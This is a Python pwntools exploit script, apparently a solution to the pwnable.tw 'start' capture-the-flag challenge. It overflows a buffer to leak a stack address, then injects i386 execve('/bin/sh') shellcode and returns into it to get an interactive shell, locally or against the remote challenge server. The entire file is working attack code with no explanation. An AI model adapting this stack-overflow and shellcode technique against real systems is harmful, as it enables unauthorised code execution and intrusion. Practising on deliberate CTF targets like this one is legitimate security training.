#!/usr/bin/python3

from pwn import *

exe = ELF("./start")

context.binary = exe

s   = lambda data: p.send(data)
sa  = lambda msg, data: p.sendafter(msg, data)
sl  = lambda data: p.sendline(data)
sla = lambda msg, data: p.sendlineafter(msg, data)
sn  = lambda num: p.send(str(num).encode())
sna = lambda msg, num: p.sendafter(msg, str(num).encode())
sln = lambda num: p.sendline(str(num).encode())
slna = lambda msg, num: p.sendlineafter(msg, str(num).encode())
def GDB():
    if not args.REMOTE:
        gdb.attach(p, gdbscript='''
        c
        ''')
        input()


if args.REMOTE:
    p = remote('chall.pwnable.tw', 10000)
else:
    p = process([exe.path])
GDB()
sa(b' CTF:', b'a'*20 + p32(0x08048086))
stack = u32(p.recv(4))
log.info(f"stack : {hex(stack)}")

shellcode = asm(
    '''
    mov al, 0x0b
    mov ebx, esp
    xor ecx, ecx
    xor edx, edx
    int 0x80
    ''', arch = 'i386'
)
shellcode = shellcode.ljust(20)
shellcode += p32(stack - 4)
shellcode += b'/bin/sh\0'
s(shellcode)


p.interactive()

